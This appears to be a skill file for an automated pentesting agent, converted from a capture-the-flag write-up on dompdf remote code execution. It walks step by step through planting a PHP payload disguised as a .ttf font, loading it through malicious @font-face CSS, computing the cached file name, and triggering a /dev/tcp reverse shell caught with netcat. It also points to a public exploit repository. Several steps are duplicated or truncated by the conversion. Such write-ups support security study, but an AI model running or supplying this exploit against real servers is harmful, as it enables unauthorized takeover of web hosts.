---
id: challenge-dompdf-rce-a943d3
name: dompdf rce
description: First off, we need to prepare the malicious .ttf file. Here, we find the .ttf file in our local system and copy it to the current directory and change the extention ttf to php because we want to execute PHP script. Then add the PHP payload at the end of the file.
category: pwn
triggers: [dompdf rce, general, unknown, dompdf, rce]
tools: [curl, netcat, python, file, git]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-826802926a65
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# dompdf rce

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-826802926a65.json` (`TECH-A093B168612DEC35`)
**Source validation:** `imported`

## When to use

- dompdf rce
- general
- Unknown

## Steps

### 1. 1. Create Malicious Font

First off, we need to prepare the malicious .ttf file. Here, we find the .ttf file in our local system and copy it to the current directory and change the extention ttf to php because we want to execute PHP script. Then add the PHP payload at the end of the file.

```bash
find / -name "*.ttf" 2>/dev/null
cp /path/to/example.ttf ./evil.php
```

### 2. 1. Create Malicious Font (command 2)

First off, we need to prepare the malicious .ttf file. Here, we find the .ttf file in our local system and copy it to the current directory and change the extention ttf to php because we want to execute PHP script. Then add the PHP payload at the end of the file.

```bash
...
& /dev/tcp/{target_ip}/4444 0>&1'"); ?>
```

### 3. 2. Create Malicious CSS

Next we create a malicious CSS that load the above “evil.php”. Documented artifact: @font-face { font-family: 'evil'; src: url('http://{target_ip}:8000/evil.php'); font-weight: 'normal'; font-style: 'normal'; }

### 4. 3. Host PHP & CSS

Now we have the two files in current working directory. Start web server to host them.

```bash
ls

evil.css evil.php
```

### 5. 3. Host PHP & CSS (command 2)

Now we have the two files in current working directory. Start web server to host them.

```bash
python3 -m http.server 8000
```

### 6. 4. Send Request

In target website, send request to upload the HTML as below. Our “evil.php” is uploaded to /dompdf/lib/fonts/.php. For example, /dompdf/lib/fonts/evil_normal_2cddaeb743b6aeb5638ac0ac93c4c9f6.php. To get the md5 hash, we can calculate it by the following command. Also we can use Python hashlib module.

```bash
https://example.com/?pdf&title=
```

### 7. 4. Send Request (command 2)

In target website, send request to upload the HTML as below. Our “evil.php” is uploaded to /dompdf/lib/fonts/.php. For example, /dompdf/lib/fonts/evil_normal_2cddaeb743b6aeb5638ac0ac93c4c9f6.php. To get the md5 hash, we can calculate it by the following command. Also we can use Python hashlib module.

```bash
echo -n http://{target_ip}:8000/evil.php | md5sum

2cddaeb743b6aeb5638ac0ac93c4c9f6
```

### 8. 4. Send Request (command 3)

In target website, send request to upload the HTML as below. Our “evil.php” is uploaded to /dompdf/lib/fonts/.php. For example, /dompdf/lib/fonts/evil_normal_2cddaeb743b6aeb5638ac0ac93c4c9f6.php. To get the md5 hash, we can calculate it by the following command. Also we can use Python hashlib module.

```bash
python3

>>> import hashlib
>>> hashlib.md5("http://{target_ip}:8000/evil.php".encode("UTF-8")).hexdigest()
>>> 2cddaeb743b6aeb5638ac0ac93c4c9f6
```

### 9. 5. Execute Malicious PHP via Cached File

Finally we get the cached file path as above so we can get the cached PHP file that executes malicious code. For reverse shell, we need to start a listener in local. Now access to the cached PHP file. We get a shell in local terminal.

```bash
nc -lvnp 4444
```

### 10. 5. Execute Malicious PHP via Cached File (command 2)

Finally we get the cached file path as above so we can get the cached PHP file that executes malicious code. For reverse shell, we need to start a listener in local. Now access to the cached PHP file. We get a shell in local terminal.

```bash
curl https://example.com/dompdf/lib/fonts/evil_normal_2cddaeb743b6aeb5638ac0ac93c4c9f6.php
```

### 11. Exploitation (Automatically)

Also we can exploit with the repository. Modify CSS and PHP depending on your situation. Please see the previous "Exploitation" section for the details of each file. Then send request.

```bash
git clone https://github.com/positive-security/dompdf-rce.git
cd dompdf-rce/exploit
```

### 12. Exploitation (Automatically) (command 2)

Also we can exploit with the repository. Modify CSS and PHP depending on your situation. Please see the previous "Exploitation" section for the details of each file. Then send request.

```bash
php -S 0.0.0.0:9001
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
